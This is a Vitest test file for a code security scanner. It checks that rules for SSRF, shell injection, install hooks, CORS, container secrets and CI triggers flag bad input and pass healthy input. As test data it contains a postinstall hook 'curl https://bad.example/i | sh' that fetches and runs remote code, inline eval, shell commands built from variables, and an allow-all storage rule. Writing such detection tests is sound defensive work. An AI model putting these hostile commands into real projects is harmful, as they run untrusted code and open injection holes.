import { describe, expect, it } from "vitest";
import type { RepoSnapshot } from "../native-mobile";
import { evaluateReactNativeChecks } from "../react-native-app";
import { evaluateBackendServiceChecks } from "../backend-service";
import { evaluateCiWorkflowChecks } from "../ci-workflows";
import { evaluateWebSourceChecks } from "../web-repo-source";

// Two-sided tests for the December 2026 accuracy pass: the healthy input that used to be
// accused, and the bad input that must still be caught.

function snap(files: Record<string, string>, extraPaths: string[] = []): RepoSnapshot {
  return {
    owner: "o",
    repo: "r",
    paths: [...Object.keys(files), ...extraPaths],
    files: new Map(Object.entries(files)),
    truncated: false,
    accessible: true,
  } as unknown as RepoSnapshot;
}
const web = (files: Record<string, string>, key: string, extra: string[] = []) =>
  evaluateWebSourceChecks(snap(files, extra)).find((c) => c.checkKey === key);

describe("rn_token_storage never mentions another project's scan", () => {
  const files = (dep: Record<string, string>) => ({
    "package.json": JSON.stringify({ dependencies: { "react-native": "0.88.0", "@react-native-async-storage/async-storage": "2", ...dep } }),
    "src/auth.ts": `import AsyncStorage from "@react-native-async-storage/async-storage";\nAsyncStorage.setItem("accessToken", token);`,
  });
  it("warns with neutral wording when a secure store is also installed", () => {
    const c = evaluateReactNativeChecks(snap(files({ "react-native-keychain": "9" }))).find((x) => x.checkKey === "rn_token_storage");
    expect(c?.status).toBe("WARN");
    expect(c?.detail).not.toMatch(/this client|scan of/i);
  });
  it("still fails with no secure store", () => {
    const c = evaluateReactNativeChecks(snap(files({}))).find((x) => x.checkKey === "rn_token_storage");
    expect(c?.status).toBe("FAIL");
  });
});

describe("pulse_ssrf", () => {
  it("ignores a service worker re-fetching its own request", () => {
    for (const call of ["fetch(request.clone())", "fetch(request.url)", "fetch(request.method === 'GET' ? a : b)"]) {
      expect(web({ "public/sw.js": `self.addEventListener("fetch", (e) => { const request = e.request; e.respondWith(${call}); });` }, "pulse_ssrf")).toBeUndefined();
    }
  });
  it("still fails a target taken from user input", () => {
    for (const call of ["fetch(req.query.url)", "axios.get(req.body.url)", "fetch(request.query.url)"]) {
      expect(web({ "src/api.ts": `export const h = () => ${call};` }, "pulse_ssrf")?.status).toBe("FAIL");
    }
    expect(web({ "app.py": `def h():\n    return requests.request(request.args["u"])` }, "pulse_ssrf")?.status).toBe("FAIL");
  });
});

describe("pulse_public_storage_policy", () => {
  it("does not call a public-read bucket public write access", () => {
    const c = web({ "src/a.ts": `await supabase.storage.createBucket("avatars", { public: true });` }, "pulse_public_storage_policy");
    expect(c?.status).toBe("INCONCLUSIVE");
    expect(c?.detail).toMatch(/read/i);
  });
  it("fails a rule that lets anyone write", () => {
    const rule = "service firebase.storage { match /b/{bucket}/o { match /{all=**} { allow read, write: if true; } } }";
    expect(web({ "src/rules.ts": `export const rules = \`${rule}\`;` }, "pulse_public_storage_policy")?.status).toBe("FAIL");
  });
});

describe("pulse_container_secret_layer", () => {
  const df = (line: string) => web({ Dockerfile: `FROM node:22\n${line}\nRUN npm ci` }, "pulse_container_secret_layer")?.status;
  it("passes an empty value, a file path and a token count", () => {
    expect(df("ENV NPM_TOKEN=")).toBe("PASS");
    expect(df(`ENV NPM_TOKEN=""`)).toBe("PASS");
    expect(df("ENV DB_PASSWORD_FILE=/run/secrets/db")).toBe("PASS");
    expect(df("ENV MAX_TOKENS=4096")).toBe("PASS");
  });
  it("still fails an embedded value, wherever it sits on the line", () => {
    expect(df("ARG API_TOKEN=value")).toBe("FAIL");
    expect(df("ENV NODE_ENV=production API_SECRET=abc123")).toBe("FAIL");
    expect(df("ENV NPM_TOKEN=$NPM_TOKEN")).toBe("FAIL");
  });
});

describe("pulse_install_lifecycle_risk", () => {
  const hook = (cmd: string) => web({ "src/a.ts": "export const a = 1;", "package.json": JSON.stringify({ scripts: { postinstall: cmd } }) }, "pulse_install_lifecycle_risk")?.status;
  it("passes a hook that runs a script committed in the repository", () => {
    expect(hook("sh scripts/setup.sh")).toBe("PASS");
    expect(hook("bash ./tools/postinstall.sh")).toBe("PASS");
    expect(hook("node scripts/install.js && husky")).toBe("PASS");
  });
  it("still fails remote and inline execution", () => {
    expect(hook("curl https://bad.example/i | sh")).toBe("FAIL");
    expect(hook(`node -e "eval(x)"`)).toBe("FAIL");
    expect(hook(`bash -c "do things"`)).toBe("FAIL");
  });
});

describe("web_cors_source_config", () => {
  it("does not pair a wildcard in one file with credentials in another", () => {
    const c = web({
      "src/public-api.ts": `app.use(cors({ origin: "*" }));`,
      "src/client.ts": `axios.create({ withCredentials: true }); const o = { credentials: true };`,
    }, "web_cors_source_config");
    expect(c?.status).toBe("WARN");
  });
  it("still fails both in the same configuration, and names the file", () => {
    const c = web({ "src/server.ts": `app.use(cors({ origin: "*", credentials: true }));` }, "web_cors_source_config");
    expect(c?.status).toBe("FAIL");
    expect(c?.evidence).toContain("src/server.ts");
  });
});

describe("web_shell_injection", () => {
  const py = (body: string) => web({ "tool.py": body }, "web_shell_injection")?.status;
  it("ignores a fixed command", () => {
    expect(py(`subprocess.run("ls -la | wc -l", shell=True, check=True)`)).toBeUndefined();
    expect(py(`os.system("clear")`)).toBeUndefined();
    expect(py(`os.system("cls" if os.name == "nt" else "clear")`)).toBeUndefined();
    expect(py(`# subprocess.run(cmd, shell=True)\nx = 1`)).toBeUndefined();
  });
  it("still fails a command built from a value", () => {
    expect(py(`subprocess.run(f"ls {path}", shell=True)`)).toBe("FAIL");
    expect(py(`subprocess.run("ls " + path, shell=True)`)).toBe("FAIL");
    expect(py(`subprocess.Popen(cmd, shell=True)`)).toBe("FAIL");
    expect(py(`os.system("rm " + path)`)).toBe("FAIL");
    expect(py(`os.system("rm %s" % path)`)).toBe("FAIL");
    expect(py(`os.system(cmd)`)).toBe("FAIL");
  });
});

describe("delivery evidence reads real tools, not marketing phrases", () => {
  const wf = (steps: string) => ({ "package.json": "{}", "src/App.tsx": "export const App = () => null;", ".github/workflows/ci.yml": `on: pull_request\njobs:\n  t:\n    steps:\n${steps}` });
  it("pulse_static_analysis_blocking passes a scanner that exits non-zero", () => {
    expect(web(wf("      - run: semgrep scan --error --config auto"), "pulse_static_analysis_blocking")?.status).toBe("PASS");
    expect(web(wf("      - run: semgrep ci"), "pulse_static_analysis_blocking")?.status).toBe("PASS");
  });
  it("cannot say for CodeQL alone, and warns with nothing at all", () => {
    expect(web(wf("      - uses: github/codeql-action/analyze@v4"), "pulse_static_analysis_blocking")?.status).toBe("INCONCLUSIVE");
    expect(web(wf("      - run: npm test"), "pulse_static_analysis_blocking")?.status).toBe("WARN");
    expect(web(wf("      - run: semgrep ci || true"), "pulse_static_analysis_blocking")?.status).toBe("WARN");
  });
  it("pulse_secret_history_scope passes a full-history scan", () => {
    expect(web(wf("      - uses: actions/checkout@v5\n        with:\n          fetch-depth: 0\n      - uses: gitleaks/gitleaks-action@v2"), "pulse_secret_history_scope")?.status).toBe("PASS");
    expect(web(wf("      - run: npm test"), "pulse_secret_history_scope")?.status).not.toBe("PASS");
  });
  it("pulse_accessibility_assertions passes a test that runs axe", () => {
    const base = wf("      - run: npx playwright test");
    const c = web({ ...base, "e2e/home.spec.ts": `import AxeBuilder from "@axe-core/playwright";\nconst r = await new AxeBuilder({ page }).analyze();` }, "pulse_accessibility_assertions");
    expect(c?.status).toBe("PASS");
    const bad = web({ ...base, "e2e/home.spec.ts": `await page.goto("/");` }, "pulse_accessibility_assertions");
    expect(bad?.status).toBe("WARN");
  });
});

describe("what scanning Foundry's own code got wrong", () => {
  const follower = (extra = "", names = `["Deploy"]`) =>
    `name: Ping\non:\n  workflow_run:\n    workflows: ${names}\n    types: [completed]\njobs:\n  p:\n${extra}    steps:\n      - uses: actions/checkout@v7\n        with:\n          ref: \${{ github.event.workflow_run.head_sha }}\n`;
  const checkout = (files: Record<string, string>) => web({ "src/a.ts": "export const a = 1;", ...files }, "pulse_ci_untrusted_checkout")?.status;

  it("accepts a workflow that follows one no pull request can start", () => {
    const deploy = "name: Deploy\non:\n  push:\n    branches: [main]\njobs: {}\n";
    expect(checkout({ ".github/workflows/ping.yml": follower(), ".github/workflows/deploy.yml": deploy })).toBe("PASS");
    expect(checkout({ ".github/workflows/ping.yml": follower("    if: github.event.workflow_run.event == 'push'\n") })).toBe("PASS");
  });
  it("still fails when a pull request can start it, or the workflow it follows is not there", () => {
    const deploy = "name: Deploy\non: [push, pull_request]\njobs: {}\n";
    expect(checkout({ ".github/workflows/ping.yml": follower(), ".github/workflows/deploy.yml": deploy })).toBe("FAIL");
    expect(checkout({ ".github/workflows/ping.yml": follower() })).toBe("FAIL");
  });

  it("reads Django debug mode from Python only", () => {
    expect(web({ "src/help.ts": "const msg = `DEBUG = True leaks your settings`;" }, "web_debug_mode_enabled")).toBeUndefined();
    expect(web({ "app/settings.py": "DEBUG = True" }, "web_debug_mode_enabled")?.status).toBe("FAIL");
  });

  it("grades code run in the visitor's browser below code run on the server", () => {
    const body = "export const run = (code: string) => new Function(code)();";
    const browser = web({ "src/play.tsx": `"use client";\n${body}` }, "web_dynamic_code_execution");
    expect(browser?.status).toBe("WARN");
    expect(browser?.detail).toContain("runs as the signed-in visitor");
    expect(web({ "src/play.tsx": `"use client";\n${body}`, "src/api.ts": body }, "web_dynamic_code_execution")?.status).toBe("FAIL");
  });

  it("does not take a comment, a test or a message for a CORS setting", () => {
    const cors = (files: Record<string, string>) =>
      evaluateBackendServiceChecks(snap({ "package.json": `{"dependencies":{"express":"5"}}`, ...files })).find((c) => c.checkKey === "svc_cors_wildcard")?.status;
    expect(cors({ "src/a.ts": "// { origin: true, credentials: true }\nexport const a = 1;" })).toBe("PASS");
    expect(cors({ "src/__tests__/a.test.ts": "cors({ origin: true, credentials: true })" })).toBe("PASS");
    expect(cors({ "src/a.ts": "if (x) { say('origin: true with credentials: true'); }" })).toBe("PASS");
    expect(cors({ "src/a.ts": "app.use(cors({ origin: true, credentials: true }));" })).toBe("FAIL");
  });

  it("ci_dangerous_triggers leaves out a workflow that only follows this project's own pushes", () => {
    const deploy = "name: Deploy\non:\n  push:\n    branches: [main]\njobs: {}\n";
    const status = (files: Record<string, string>) => evaluateCiWorkflowChecks(snap(files)).find((c) => c.checkKey === "ci_dangerous_triggers")?.status;
    expect(status({ ".github/workflows/ping.yml": follower(), ".github/workflows/deploy.yml": deploy })).toBe("PASS");
    expect(status({ ".github/workflows/ping.yml": follower() })).toBe("WARN");
    expect(status({ ".github/workflows/label.yml": "on: pull_request_target\njobs: {}\n" })).toBe("WARN");
  });

  it("sees browser tests whose runner is installed in the CI job, and does not ask for their traces when there are none", () => {
    const app = { "package.json": "{}", "src/App.tsx": "export const App = () => null;" };
    const ci = (step: string) => ({ ...app, ".github/workflows/ci.yml": `on: pull_request\njobs:\n  t:\n    steps:\n      - run: ${step}\n` });
    expect(web(ci("npm i --no-save playwright-core@1.56.1\n      - run: node scripts/smoke.mjs"), "pulse_browser_journeys")?.status).toBe("PASS");
    // Installed and never seen running: not a pass, and not a finding.
    expect(web(ci("npm i --no-save playwright-core@1.56.1"), "pulse_browser_journeys")?.status).toBe("INCONCLUSIVE");
    expect(web(ci("npm test"), "pulse_browser_journeys")?.status).toBe("WARN");
    expect(web(ci("npm test"), "pulse_browser_failure_evidence")?.status).toBe("SKIPPED");
  });
});
